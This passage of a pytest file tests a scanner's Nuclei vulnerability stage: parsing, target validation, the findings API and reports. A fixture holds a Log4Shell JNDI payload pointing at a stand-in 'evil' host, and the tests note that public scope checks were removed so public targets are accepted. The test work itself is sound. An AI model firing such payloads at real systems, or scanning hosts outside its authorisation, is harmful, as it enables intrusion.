"""Nuclei vulnerability-scanning tests (SQLite, TestClient, fake binaries).

No live nuclei, nmap, Redis or Postgres is needed: the Nuclei and nmap
binaries are replaced with small fake scripts (tmp_path) that write the
same outputs the real tools would. What SQLite CANNOT prove (and only
live Postgres can): the 0003 migration's DDL against a real Postgres
server, and enum behaviour — 0003 deliberately uses no Postgres ENUM
for severity, so there is no enum-label trap to hit (see the project notes,
migration 0002).
"""
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import uuid
from pathlib import Path

import pytest

from backend.app.database import SessionLocal
from backend.app.models import Device, Scan, ScanStatus, VulnerabilityFinding
from scanner.nuclei_runner import (
    DEFAULT_EXCLUDE_TAGS, build_nuclei_args, build_nuclei_targets,
    parse_nuclei_jsonl_line, run_nuclei_stage, validate_nuclei_targets,
)
from scanner.nmap_runner import TargetValidationError

ROOT = Path(__file__).resolve().parents[1]

FULL_LINE = json.dumps({
    "template-id": "http/cves/2021/CVE-2021-44228",
    "template-path": "http/cves/2021/CVE-2021-44228.yaml",
    "info": {
        "name": "Apache Log4j2 Remote Code Execution",
        "author": ["pdteam"],
        "tags": ["cve2021", "rce", "log4j"],
        "severity": "critical",
        "description": "Apache Log4j2 vulnerable to RCE via JNDI.",
        "reference": ["https://logging.apache.org/log4j/2.x/security.html"],
        "classification": {"cve-id": ["CVE-2021-44228"], "cwe-id": ["CWE-917", "CWE-502"]},
        "remediation": "Upgrade Log4j2 to 2.17.0 or later.",
    },
    "type": "http",
    "host": "http://192.168.1.10:8080",
    "matched-at": "http://192.168.1.10:8080/test?x=${jndi:ldap://evil/}",
    "ip": "192.168.1.10",
    "port": 8080,
    "timestamp": "2026-11-28T01:00:00Z",
})

MINIMAL_LINE = json.dumps({
    "template-id": "http/technologies/nginx-detect",
    "info": {"name": "Nginx Detection", "severity": "info"},
    "host": "192.168.1.10:80",
    "matched-at": "http://192.168.1.10:80/",
})


# --- JSONL parsing -------------------------------------------------------

def test_parse_full_jsonl_line():
    f = parse_nuclei_jsonl_line(FULL_LINE)
    assert f is not None
    assert f["template_id"] == "http/cves/2021/CVE-2021-44228"
    assert f["name"] == "Apache Log4j2 Remote Code Execution"
    assert f["severity"] == "critical"
    assert f["host"] == "192.168.1.10"
    assert f["port"] == 8080
    assert f["protocol"] == "http"
    assert f["matched_at"] == "http://192.168.1.10:8080/test?x=${jndi:ldap://evil/}"
    assert f["remediation"] == "Upgrade Log4j2 to 2.17.0 or later."
    assert "CVE-2021-44228" in f["reference"]
    assert "CWE-917" in f["reference"] and "CWE-502" in f["reference"]
    assert "https://logging.apache.org/log4j/2.x/security.html" in f["reference"]


def test_parse_minimal_line_uses_defaults_for_missing_optional_fields():
    f = parse_nuclei_jsonl_line(MINIMAL_LINE)
    assert f is not None
    assert f["template_id"] == "http/technologies/nginx-detect"
    assert f["severity"] == "info"
    assert f["host"] == "192.168.1.10"
    assert f["port"] == 80
    assert f["description"] is None
    assert f["reference"] is None
    assert f["remediation"] is None


def test_parse_severity_mapping_unknown_and_uppercase():
    line = json.dumps({"template-id": "x/y", "info": {"severity": "CRITICAL"},
                       "host": "192.168.1.1"})
    assert parse_nuclei_jsonl_line(line)["severity"] == "critical"
    line = json.dumps({"template-id": "x/y", "info": {"severity": "weird"},
                       "host": "192.168.1.1"})
    assert parse_nuclei_jsonl_line(line)["severity"] == "info"
    line = json.dumps({"template-id": "x/y", "info": {}, "host": "192.168.1.1"})
    assert parse_nuclei_jsonl_line(line)["severity"] == "info"


def test_parse_malformed_lines_return_none_without_crashing():
    assert parse_nuclei_jsonl_line("not json at all") is None
    assert parse_nuclei_jsonl_line("") is None
    assert parse_nuclei_jsonl_line("[1, 2, 3]") is None
    assert parse_nuclei_jsonl_line(json.dumps({"info": {"severity": "high"}})) is None
    assert parse_nuclei_jsonl_line(json.dumps({"template-id": "x", "host": ""})) is None


# --- Target building -----------------------------------------------------

def test_build_nuclei_targets_prefers_http_and_only_open_tcp():
    hosts = [{"ip": "192.168.1.10", "ports": [
        {"port": 80, "protocol": "tcp", "state": "open", "service": "http"},
        {"port": 443, "protocol": "tcp", "state": "open", "service": None},
        {"port": 22, "protocol": "tcp", "state": "open", "service": "ssh"},
        {"port": 9100, "protocol": "tcp", "state": "open", "service": "jetdirect"},
        {"port": 8080, "protocol": "tcp", "state": "closed", "service": "http"},
        {"port": 53, "protocol": "udp", "state": "open", "service": "domain"},
    ]}]
    assert build_nuclei_targets(hosts) == [
        "http://192.168.1.10:80", "http://192.168.1.10:443",
        "192.168.1.10:22", "192.168.1.10:9100",
    ]
    assert build_nuclei_targets([]) == []
    assert build_nuclei_targets([{"ip": "192.168.1.11", "ports": []}]) == []


# --- Allowlist enforcement -------------------------------------------------

def test_validate_nuclei_targets_accepts_public_host():
    # Public scope checks were removed 2026-11-29: a public Nuclei
    # target is accepted like any other. Blocked ranges are still
    # refused (loopback below).
    validate_nuclei_targets(["http://8.8.8.8:80", "192.168.1.1:22"])  # no raise
    validate_nuclei_targets(["http://192.168.1.1:80", "10.0.0.5:22"])  # no raise
    with pytest.raises(TargetValidationError):
        validate_nuclei_targets(["http://127.0.0.1:80"])


def _write_script(path: Path, body: str) -> str:
    path.write_text(body)
    path.chmod(0o755)
    return str(path)


def test_run_nuclei_stage_accepts_public_target_and_invokes_binary(
        client, tmp_path, monkeypatch):
    """Public scope checks were removed 2026-11-29: a public target no
    longer raises before invocation — the fake binary IS started and
    the stage returns its (empty) result."""
    log = tmp_path / "invoked.txt"
    fake = _write_script(tmp_path / "fake-nuclei", "#!/bin/sh\necho invoked >> " + str(log) + "\n")
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "dummy.yaml").write_text("id: dummy\n")
    monkeypatch.setenv("NUCLEI_PATH", fake)
    monkeypatch.setenv("NUCLEI_TEMPLATES_DIR", str(templates))
    monkeypatch.setenv("SCAN_OUTPUT_DIR", str(tmp_path))
    db = SessionLocal()
    try:
        scan = Scan(scan_type="standard", targets=["8.8.8.8"],
                    status=ScanStatus.RUNNING, vulnerability_scan=True)
        db.add(scan)
        db.commit()
        out = run_nuclei_stage(db, scan, [{"ip": "8.8.8.8", "ports": [
            {"port": 80, "protocol": "tcp", "state": "open", "service": "http"}]}])
        assert log.exists(), "nuclei must run for a public target now"
        assert out["targets"] == 1 and out["findings"] == 0, out
    finally:
        db.close()


# --- Fake-binary stage runs -------------------------------------------------

FAKE_NUCLEI = '''#!/usr/bin/env python3
import json, os, sys
argv = sys.argv[1:]
out = argv[argv.index("-o") + 1]
with open(os.environ["FAKE_NUCLEI_ARGV_LOG"], "w") as f:
    f.write(" ".join(argv))
lines = [
    json.dumps({"template-id": "http/cves/2021/CVE-2021-44228",
                "info": {"name": "Apache Log4j2 RCE", "severity": "critical",
                         "description": "Log4j2 RCE.",
                         "classification": {"cve-id": ["CVE-2021-44228"]}},
                "type": "http", "host": "http://192.168.1.10:8080",
                "matched-at": "http://192.168.1.10:8080/?x=1",
                "ip": "192.168.1.10", "port": 8080}),
    "this line is not json and must be skipped",
    json.dumps({"template-id": "ssl/tls-version-detect",
                "info": {"name": "TLS Version Detection", "severity": "info"},
                "type": "tcp", "host": "192.168.1.10:443",
                "matched-at": "192.168.1.10:443", "ip": "192.168.1.10", "port": 443}),
]
with open(out, "w") as f:
    f.write("\\n".join(lines) + "\\n")
'''

FAKE_NMAP_XML = '''<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" version="7.95">
<host><status state="up"/><address addr="192.168.1.10" addrtype="ipv4"/>
<hostnames><hostname name="nas.local" type="PTR"/></hostnames>
<ports>
<port protocol="tcp" portid="80"><state state="open"/><service name="http" product="nginx" version="1.18.0"/></port>
<port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="8.9p1"/></port>
</ports></host>
<runstats><finished time="1793000001" elapsed="1.00" exit="success"/><hosts up="1" down="0" total="1"/></runstats>
</nmaprun>
'''

FAKE_NMAP = '''#!/usr/bin/env python3
import sys
argv = sys.argv[1:]
out = argv[argv.index("-oX") + 1]
with open(out, "w") as f:
    f.write(open(%r).read())
print("Nmap scan report for 192.168.1.10")
'''


def _setup_fake_nuclei(tmp_path, monkeypatch):
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "dummy.yaml").write_text("id: dummy\n")
    argv_log = tmp_path / "nuclei-argv.txt"
    fake = _write_script(tmp_path / "fake-nuclei", FAKE_NUCLEI)
    monkeypatch.setenv("NUCLEI_PATH", fake)
    monkeypatch.setenv("NUCLEI_TEMPLATES_DIR", str(templates))
    monkeypatch.setenv("FAKE_NUCLEI_ARGV_LOG", str(argv_log))
    monkeypatch.setenv("SCAN_OUTPUT_DIR", str(tmp_path))
    return argv_log


def test_run_nuclei_stage_persists_findings_and_skips_malformed(
        client, tmp_path, monkeypatch):
    argv_log = _setup_fake_nuclei(tmp_path, monkeypatch)
    db = SessionLocal()
    try:
        dev = Device(ip="192.168.1.10", hostname="nas.local", status="active")
        db.add(dev)
        scan = Scan(scan_type="standard", targets=["192.168.1.10"],
                    status=ScanStatus.RUNNING, vulnerability_scan=True)
        db.add(scan)
        db.commit()
        scan_id, dev_id = scan.id, dev.id
        hosts = [{"ip": "192.168.1.10", "ports": [
            {"port": 8080, "protocol": "tcp", "state": "open", "service": "http"},
            {"port": 443, "protocol": "tcp", "state": "open", "service": "https"}]}]
        out = run_nuclei_stage(db, scan, hosts)
        # progress_note was added after this test was written (the
        # post-Nmap stage hook surfaces it as the scan's progress line);
        # assert the payload keys, not exact dict equality.
        assert out["targets"] == 2 and out["findings"] == 2 and out["skipped_lines"] == 1, out
        rows = db.query(VulnerabilityFinding).filter(
            VulnerabilityFinding.scan_id == scan_id).order_by(
            VulnerabilityFinding.severity).all()
        assert len(rows) == 2
        crit = next(r for r in rows if r.severity == "critical")
        assert crit.template_id == "http/cves/2021/CVE-2021-44228"
        assert crit.device_id == dev_id and crit.host == "192.168.1.10"
        assert crit.port == 8080 and "CVE-2021-44228" in (crit.reference or "")
        # Exclusion flags are always passed: dos/intrusive must be off,
        # and template updates never happen mid-scan (-duc disables the
        # automatic template-update check).
        argv = argv_log.read_text()
        assert "-duc" in argv.split()
        assert "-etags" in argv.split()
        etags = argv.split()[argv.split().index("-etags") + 1].split(",")
        assert {"dos", "intrusive", "fuzz", "bruteforce", "default-login"} <= set(etags)
        assert "-jsonl" in argv.split()
    finally:
        db.close()


def test_run_nuclei_stage_fails_loudly_when_binary_missing(
        client, tmp_path, monkeypatch):
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "dummy.yaml").write_text("id: dummy\n")
    monkeypatch.setenv("NUCLEI_PATH", "/nonexistent/nuclei")
    monkeypatch.setenv("NUCLEI_TEMPLATES_DIR", str(templates))
    monkeypatch.setenv("SCAN_OUTPUT_DIR", str(tmp_path))
    db = SessionLocal()
    try:
        scan = Scan(scan_type="standard", targets=["192.168.1.10"],
                    status=ScanStatus.RUNNING, vulnerability_scan=True)
        db.add(scan)
        db.commit()
        with pytest.raises(RuntimeError, match="nuclei binary not found"):
            run_nuclei_stage(db, scan, [{"ip": "192.168.1.10", "ports": [
                {"port": 80, "protocol": "tcp", "state": "open", "service": "http"}]}])
    finally:
        db.close()


def test_build_nuclei_args_excludes_intrusive_tags_and_never_updates():
    argv = build_nuclei_args(targets_file="/tmp/t.txt", output_file="/tmp/o.jsonl")
    # -duc disables the automatic template-update check. (The older
    # -nut flag does not exist in Nuclei v3.11.1 — the real binary
    # rejects it; verified against `nuclei -h` 2026-11-28.)
    assert "-duc" in argv
    assert "-nut" not in argv
    assert "-update-templates" not in argv
    assert set(DEFAULT_EXCLUDE_TAGS) >= {"dos", "intrusive", "fuzz", "bruteforce",
                                         "local", "txt-service", "default-login"}
    etags = argv[argv.index("-etags") + 1].split(",")
    assert set(etags) == set(DEFAULT_EXCLUDE_TAGS)
    assert "-jsonl" in argv and "-omit-raw" in argv


# --- Full pipeline with fake nmap + fake nuclei -----------------------------

def test_full_scan_pipeline_with_nuclei_stage(client, tmp_path, monkeypatch):
    """run_scan with fake nmap + fake nuclei: Nmap upserts the device,
    the Nuclei stage runs on the discovered ports, scan COMPLETES with
    findings persisted."""
    _setup_fake_nuclei(tmp_path, monkeypatch)
    xml_path = tmp_path / "fake.xml"
    xml_path.write_text(FAKE_NMAP_XML)
    fake_nmap = _write_script(tmp_path / "fake-nmap", FAKE_NMAP % str(xml_path))
    monkeypatch.setenv("NMAP_PATH", fake_nmap)
    from scanner.nmap_runner import run_scan as _run_scan
    db = SessionLocal()
    try:
        scan = Scan(scan_type="standard", targets=["192.168.1.10"],
                    status=ScanStatus.PENDING, vulnerability_scan=True)
        db.add(scan)
        db.commit()
        # UUID object, not str: SQLite's postgresql.UUID bind processor
        # calls value.hex, which str lacks (Postgres accepts str fine).
        scan_id = scan.id
        out = _run_scan(scan_id)
        assert out["hosts"] == 1 and out["ports"] == 2, out
        db.expire_all()
        scan = db.query(Scan).filter(Scan.id == scan_id).first()
        assert scan.status == ScanStatus.COMPLETED, scan.error
        assert scan.stage == "completed"
        assert "Nuclei:" in (scan.progress_note or ""), scan.progress_note
        findings = db.query(VulnerabilityFinding).filter(
            VulnerabilityFinding.scan_id == scan_id).all()
        assert len(findings) == 2, [(f.template_id, f.severity) for f in findings]
        dev = db.query(Device).filter(Device.ip == "192.168.1.10").first()
        assert dev is not None and dev.hostname == "nas.local"
    finally:
        db.close()


def test_scan_without_vulnerability_flag_never_runs_nuclei(
        client, tmp_path, monkeypatch):
    """vulnerability_scan=false must behave exactly as before: even with
    a Nuclei binary that would fail, the scan completes and no findings
    appear (Nuclei is never invoked)."""
    xml_path = tmp_path / "fake.xml"
    xml_path.write_text(FAKE_NMAP_XML)
    fake_nmap = _write_script(tmp_path / "fake-nmap", FAKE_NMAP % str(xml_path))
    monkeypatch.setenv("NMAP_PATH", fake_nmap)
    monkeypatch.setenv("NUCLEI_PATH", "/bin/false")  # would fail if invoked
    monkeypatch.setenv("SCAN_OUTPUT_DIR", str(tmp_path))
    from scanner.nmap_runner import run_scan as _run_scan
    db = SessionLocal()
    try:
        scan = Scan(scan_type="standard", targets=["192.168.1.10"],
                    status=ScanStatus.PENDING, vulnerability_scan=False)
        db.add(scan)
        db.commit()
        scan_id = scan.id  # UUID object, not str (see note above)
        out = _run_scan(scan_id)
        assert out["hosts"] == 1
        db.expire_all()
        scan = db.query(Scan).filter(Scan.id == scan_id).first()
        assert scan.status == ScanStatus.COMPLETED, scan.error
        assert db.query(VulnerabilityFinding).filter(
            VulnerabilityFinding.scan_id == scan_id).count() == 0
    finally:
        db.close()


def test_full_scan_pipeline_nuclei_failure_fails_scan(
        client, tmp_path, monkeypatch):
    """A Nuclei error fails the scan loudly (status FAILED + error),
    never a silent skip."""
    xml_path = tmp_path / "fake.xml"
    xml_path.write_text(FAKE_NMAP_XML)
    fake_nmap = _write_script(tmp_path / "fake-nmap", FAKE_NMAP % str(xml_path))
    monkeypatch.setenv("NMAP_PATH", fake_nmap)
    templates = tmp_path / "templates"
    templates.mkdir()
    (templates / "dummy.yaml").write_text("id: dummy\n")
    monkeypatch.setenv("NUCLEI_PATH", "/bin/false")
    monkeypatch.setenv("NUCLEI_TEMPLATES_DIR", str(templates))
    monkeypatch.setenv("SCAN_OUTPUT_DIR", str(tmp_path))
    from scanner.nmap_runner import run_scan as _run_scan
    db = SessionLocal()
    try:
        scan = Scan(scan_type="standard", targets=["192.168.1.10"],
                    status=ScanStatus.PENDING, vulnerability_scan=True)
        db.add(scan)
        db.commit()
        scan_id = scan.id  # UUID object, not str (see note above)
        with pytest.raises(RuntimeError, match="Nuclei stage failed"):
            _run_scan(scan_id)
        db.expire_all()
        scan = db.query(Scan).filter(Scan.id == scan_id).first()
        assert scan.status == ScanStatus.FAILED
        assert "Nuclei stage failed" in (scan.error or "")
    finally:
        db.close()


# --- ScanCreate flag ---------------------------------------------------------

def test_scan_create_vulnerability_flag_and_type_implies_it(client, auth_headers):
    r = client.post("/api/v1/scans", json={"targets": ["192.168.1.10"], "scan_type": "standard",
                                           "vulnerability_scan": True}, headers=auth_headers)
    assert r.status_code == 201, r.text
    assert r.json()["vulnerability_scan"] is True
    # scan_type "vulnerability" implies vulnerability_scan=True AND keeps
    # the NSE vuln type (normalised to "vuln").
    r = client.post("/api/v1/scans", json={"targets": ["192.168.1.10"],
                                           "scan_type": "vulnerability"}, headers=auth_headers)
    assert r.status_code == 201, r.text
    assert r.json()["scan_type"] == "vuln"
    assert r.json()["vulnerability_scan"] is True
    # Default: no Nuclei stage. (Only 3 scans are created here: a 4th
    # pending scan would hit MAX_CONCURRENT_SCANS=3 and 429 — the
    # literal "vuln" type is covered by test_vuln_scan_create_normalises_type.)
    r = client.post("/api/v1/scans", json={"targets": ["192.168.1.10"], "scan_type": "standard"},
                    headers=auth_headers)
    assert r.status_code == 201 and r.json()["vulnerability_scan"] is False, r.text


# --- Findings API ------------------------------------------------------------

def _seed_findings():
    db = SessionLocal()
    try:
        dev = Device(ip="192.168.1.10", hostname="nas.local", status="active")
        db.add(dev)
        scan = Scan(scan_type="vuln", targets=["192.168.1.10"],
                    status=ScanStatus.COMPLETED, vulnerability_scan=True)
        db.add(scan)
        db.flush()
        rows = [
            VulnerabilityFinding(scan_id=scan.id, device_id=dev.id, host="192.168.1.10",
                                 port=8080, protocol="http", template_id="http/cves/2021/CVE-2021-44228",
                                 name="Apache Log4j2 RCE", severity="critical",
                                 description="Log4j2 RCE.", matched_at="http://192.168.1.10:8080/?x=1",
                                 reference="CVE-2021-44228"),
            VulnerabilityFinding(scan_id=scan.id, device_id=dev.id, host="192.168.1.10",
                                 port=443, protocol="tcp", template_id="ssl/tls-version-detect",
                                 name="TLS Version Detection", severity="info",
                                 matched_at="192.168.1.10:443"),
            VulnerabilityFinding(scan_id=scan.id, device_id=None, host="192.168.1.11",
                                 port=80, protocol="http", template_id="http/technologies/nginx-detect",
                                 name="Nginx Detection", severity="low",
                                 matched_at="http://192.168.1.11:80/"),
        ]
        db.add_all(rows)
        db.commit()
        return str(scan.id), str(dev.id), [str(r.id) for r in rows]
    finally:
        db.close()


def test_findings_api_contract(client, auth_headers):
    scan_id, dev_id, ids = _seed_findings()
    # Unauthenticated -> 401.
    assert client.get("/api/v1/findings").status_code == 401
    # List + X-Total-Count, newest first.
    r = client.get("/api/v1/findings", headers=auth_headers)
    assert r.status_code == 200, r.text
    assert r.headers["X-Total-Count"] == "3" and len(r.json()) == 3
    # Filters.
    r = client.get("/api/v1/findings?severity=critical", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "1" and r.json()[0]["template_id"].endswith("CVE-2021-44228")
    r = client.get(f"/api/v1/findings?scan_id={scan_id}&severity=info", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "1"
    r = client.get(f"/api/v1/findings?device_id={dev_id}", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "2"
    r = client.get("/api/v1/findings?search=log4j", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "1"
    r = client.get("/api/v1/findings?search=192.168.1.11", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "1"
    r = client.get("/api/v1/findings?skip=0&limit=2", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "3" and len(r.json()) == 2
    assert client.get("/api/v1/findings?severity=bogus", headers=auth_headers).status_code == 400
    # One finding.
    r = client.get(f"/api/v1/findings/{ids[0]}", headers=auth_headers)
    assert r.status_code == 200 and r.json()["severity"] == "critical"
    assert r.json()["protocol"] == "http" and r.json()["matched_at"].startswith("http://192.168.1.10")
    assert client.get(f"/api/v1/findings/{uuid.uuid4()}", headers=auth_headers).status_code == 404
    # Summary.
    r = client.get("/api/v1/findings/summary", headers=auth_headers)
    assert r.status_code == 200 and r.json() == {
        "critical": 1, "high": 0, "medium": 0, "low": 1, "info": 1, "total": 3,
        "by_source": {"nuclei": 3, "zap": 0, "metasploit": 0, "nse": 0,
                      "default-creds": 0, "whatweb": 0, "nikto": 0,
                      "gobuster": 0, "ffuf": 0, "snmp": 0, "misp-ioc": 0,
                      # 1.27.0 Deep Discovery sources, all 0 here.
                      "snmp-deep": 0, "neighbours": 0, "wmi": 0, "sweep": 0,
                      "zeroconf": 0, "banner": 0, "flow": 0,
                      "firewall-rules": 0, "firewall-nat": 0,
                      "firewall-vpn": 0, "correlation": 0},
        "with_cve": 1, "full_mode": 0,
        "by_host": [{"host": "192.168.1.10", "device_id": dev_id, "count": 2},
                    {"host": "192.168.1.11", "device_id": None, "count": 1}]}, r.text
    r = client.get(f"/api/v1/findings/summary?device_id={dev_id}", headers=auth_headers)
    assert r.json() == {"critical": 1, "high": 0, "medium": 0, "low": 0, "info": 1, "total": 2,
                        "by_source": {"nuclei": 2, "zap": 0, "metasploit": 0, "nse": 0,
                                      "default-creds": 0, "whatweb": 0, "nikto": 0,
                                      "gobuster": 0, "ffuf": 0, "snmp": 0,
                                      "misp-ioc": 0,
                                      # 1.27.0 Deep Discovery sources, all 0 here.
                                      "snmp-deep": 0, "neighbours": 0, "wmi": 0, "sweep": 0,
                                      "zeroconf": 0, "banner": 0, "flow": 0,
                                      "firewall-rules": 0, "firewall-nat": 0,
                                      "firewall-vpn": 0, "correlation": 0},
                        "with_cve": 1, "full_mode": 0,
                        "by_host": [{"host": "192.168.1.10", "device_id": dev_id, "count": 2}]}
    # Per-scan and per-device endpoints.
    r = client.get(f"/api/v1/scans/{scan_id}/findings", headers=auth_headers)
    assert r.status_code == 200 and r.headers["X-Total-Count"] == "3", r.text
    r = client.get(f"/api/v1/scans/{scan_id}/findings?severity=low", headers=auth_headers)
    assert r.headers["X-Total-Count"] == "1"
    assert client.get(f"/api/v1/scans/{uuid.uuid4()}/findings", headers=auth_headers).status_code == 404
    r = client.get(f"/api/v1/devices/{dev_id}/findings", headers=auth_headers)
    assert r.status_code == 200 and r.headers["X-Total-Count"] == "2", r.text
    assert client.get(f"/api/v1/devices/{uuid.uuid4()}/findings", headers=auth_headers).status_code == 404


def test_findings_cve_and_host_filters(client, auth_headers):
    """A8: the numbers on the Vulnerabilities page must filter the list.
    Seed: 1 critical with CVE-2021-44228 on 192.168.1.10, 1 info on
    .10 with no CVE, 1 low on 192.168.1.11 with no CVE."""
    scan_id, dev_id, ids = _seed_findings()

    def total(path):
        r = client.get(path, headers=auth_headers)
        assert r.status_code == 200, r.text
        return int(r.headers["X-Total-Count"])

    # has_cve — both directions, and the no-CVE side includes the
    # NULL-reference rows (coalesce, not NULL-propagating NOT).
    assert total("/api/v1/findings?has_cve=true") == 1
    assert total("/api/v1/findings?has_cve=false") == 2
    # One CVE id (case-insensitive); a malformed id is a 400, a real
    # but absent id matches nothing.
    assert total("/api/v1/findings?cve=CVE-2021-44228") == 1
    assert total("/api/v1/findings?cve=cve-2021-44228") == 1
    assert total("/api/v1/findings?cve=CVE-1999-0001") == 0
    assert client.get("/api/v1/findings?cve=bogus", headers=auth_headers).status_code == 400
    # Host (exact IP).
    assert total("/api/v1/findings?host=192.168.1.10") == 2
    assert total("/api/v1/findings?host=192.168.1.11") == 1
    assert total("/api/v1/findings?host=192.168.1.99") == 0
    # Filters combine: the CVE row is the only critical on .10.
    assert total("/api/v1/findings?host=192.168.1.10&severity=critical") == 1
    assert total("/api/v1/findings?host=192.168.1.10&has_cve=false") == 1
    # Scoped endpoints honour the new filters too.
    assert total(f"/api/v1/scans/{scan_id}/findings?has_cve=true") == 1
    assert total(f"/api/v1/devices/{dev_id}/findings?host=192.168.1.10") == 2

    # Summary facets: each facet excludes its own dimension so the
    # counts reconcile with the list under the other filters.
    s = client.get("/api/v1/findings/summary?severity=critical", headers=auth_headers).json()
    assert s["critical"] == 1 and s["info"] == 1 and s["low"] == 1 and s["total"] == 3
    assert s["by_source"] == {"nuclei": 1, "zap": 0, "metasploit": 0, "nse": 0,
                              "default-creds": 0, "whatweb": 0, "nikto": 0,
                              "gobuster": 0, "ffuf": 0, "snmp": 0,
                              "misp-ioc": 0,
                              # 1.27.0 Deep Discovery sources, all 0 here.
                              "snmp-deep": 0, "neighbours": 0, "wmi": 0, "sweep": 0,
                              "zeroconf": 0, "banner": 0, "flow": 0,
                              "firewall-rules": 0, "firewall-nat": 0,
                              "firewall-vpn": 0, "correlation": 0}
    assert s["with_cve"] == 1 and s["by_host"] == [
        {"host": "192.168.1.10", "device_id": dev_id, "count": 1}]
    s = client.get("/api/v1/findings/summary?source=nuclei", headers=auth_headers).json()
    assert s["total"] == 3 and s["by_source"]["nuclei"] == 3 and s["with_cve"] == 1
    s = client.get("/api/v1/findings/summary?has_cve=true", headers=auth_headers).json()
    assert s["critical"] == 1 and s["info"] == 0 and s["total"] == 1
    assert s["with_cve"] == 1  # with_cve excludes the has_cve filter
    assert s["by_host"] == [{"host": "192.168.1.10", "device_id": dev_id, "count": 1}]
    s = client.get("/api/v1/findings/summary?host=192.168.1.11", headers=auth_headers).json()
    assert s["low"] == 1 and s["total"] == 1 and s["with_cve"] == 0
    assert s["by_host"] == [{"host": "192.168.1.10", "device_id": dev_id, "count": 2},
                            {"host": "192.168.1.11", "device_id": None, "count": 1}]
    s = client.get("/api/v1/findings/summary?cve=CVE-2021-44228", headers=auth_headers).json()
    assert s["total"] == 1 and s["with_cve"] == 1
    # Archived scoping: the seed has no archived rows, so archived=true
    # counts nothing (previously the summary counted archived rows
    # while the list defaulted to active-only, so totals disagreed).
    s = client.get("/api/v1/findings/summary?archived=true", headers=auth_headers).json()
    assert s["total"] == 0 and s["with_cve"] == 0 and s["by_host"] == []


def test_by_host_query_compiles_for_postgres_without_max_uuid():
    """Regression (found live 2026-11-28): the first A8 summary used
    func.max(device_id); Postgres has no max(uuid), so the live
    endpoint 500'd with 'function max(uuid) does not exist'. SQLite
    allows max() on anything, so the endpoint tests above cannot catch
    it — only a PostgreSQL-dialect compile of the real query can."""
    from sqlalchemy.dialects import postgresql

    from backend.app.api.v1.findings import _by_host_query
    from backend.app.database import SessionLocal
    from backend.app.models import VulnerabilityFinding

    q = _by_host_query(SessionLocal().query(VulnerabilityFinding))
    sql = str(q.statement.compile(dialect=postgresql.dialect()))
    assert "max(" not in sql.lower()
    assert "group by" in sql.lower()


def test_findings_readable_by_junior_role(client, auth_headers):
    _seed_findings()
    r = client.post("/api/v1/users", json={"username": "reader", "email": "ro@example.com",
                                           "password": "Str0ngPass!", "role": "junior"},
                    headers=auth_headers)
    assert r.status_code == 201, r.text
    r = client.post("/api/v1/auth/login", data={"username": "reader", "password": "Str0ngPass!"})
    assert r.status_code == 200, r.text
    ro = {"Authorization": f"Bearer {r.json()['access_token']}"}
    assert client.get("/api/v1/findings", headers=ro).status_code == 200
    assert client.get("/api/v1/findings/summary", headers=ro).status_code == 200


# --- Reports with findings -----------------------------------------------------

pdftotext = shutil.which("pdftotext")
needs_tools = pytest.mark.skipif(not pdftotext, reason="pdftotext not available")


def _pdf_text(pdf_bytes):
    return subprocess.run([pdftotext, "-", "-"], input=pdf_bytes,
                          capture_output=True, check=True).stdout.decode()


def _present(needle, text):
    flat_nl = text.replace("\n", "")
    flat_ws = re.sub(r"\s+", "", text)
    return needle in flat_nl or re.sub(r"\s+", "", needle) in flat_ws


def test_csv_report_includes_findings_section(client, auth_headers):
    _seed_findings()
    r = client.post("/api/v1/reports",
                    json={"title": "csv findings", "report_type": "scan_summary", "format": "csv"},
                    headers=auth_headers)
    assert r.status_code == 201, r.text
    dl = client.get(f"/api/v1/reports/{r.json()['id']}/download", headers=auth_headers)
    assert dl.status_code == 200
    text = dl.content.decode()
    assert "Findings" in text
    assert "http/cves/2021/CVE-2021-44228" in text
    assert "Apache Log4j2 RCE" in text and "critical" in text
    assert "http://192.168.1.10:8080/?x=1" in text


def test_csv_report_without_findings_is_unchanged(client, auth_headers):
    r = client.post("/api/v1/reports",
                    json={"title": "csv no findings", "report_type": "inventory", "format": "csv"},
                    headers=auth_headers)
    assert r.status_code == 201, r.text
    dl = client.get(f"/api/v1/reports/{r.json()['id']}/download", headers=auth_headers)
    assert dl.status_code == 200
    assert "Findings" not in dl.content.decode()


@needs_tools
def test_pdf_report_includes_findings_without_truncation(client, auth_headers):
    _seed_findings()
    r = client.post("/api/v1/reports",
                    json={"title": "pdf findings", "report_type": "scan_summary", "format": "pdf"},
                    headers=auth_headers)
    assert r.status_code == 201, r.text
    dl = client.get(f"/api/v1/reports/{r.json()['id']}/download", headers=auth_headers)
    assert dl.status_code == 200 and dl.content.startswith(b"%PDF")
    text = _pdf_text(dl.content)
    assert "Vulnerability Findings (3)" in text
    assert _present("http/cves/2021/CVE-2021-44228", text)
    assert _present("Apache Log4j2 RCE", text)
    assert _present("http://192.168.1.10:8080/?x=1", text)
    assert _present("192.168.1.10:8080", text)


# --- Migration 0003 --------------------------------------------------------------

def _load_migration():
    spec = importlib.util.spec_from_file_location(
        "m0003_nuclei", str(ROOT / "backend/alembic/versions/0003_vulnerability_findings.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_migration_0003_creates_table_and_column_on_sqlite():
    """Execute the real 0003 upgrade()/downgrade() against SQLite (the
    full `alembic upgrade head` chain cannot run on SQLite: 0002's
    `ALTER TYPE ... ADD VALUE` is Postgres-only — see the offline
    render test below for the chain check)."""
    from sqlalchemy import create_engine, inspect, text
    from alembic.runtime.migration import MigrationContext
    from alembic.operations import Operations

    mod = _load_migration()
    assert mod.revision == "0003" and mod.down_revision == "0002"
    eng = create_engine("sqlite://")
    with eng.begin() as conn:
        conn.execute(text("CREATE TABLE scans (id CHAR(32) PRIMARY KEY, scan_type VARCHAR(50))"))
        conn.execute(text("CREATE TABLE devices (id CHAR(32) PRIMARY KEY)"))
        ctx = MigrationContext.configure(conn)
        with ctx.begin_transaction():
            with Operations.context(ctx):
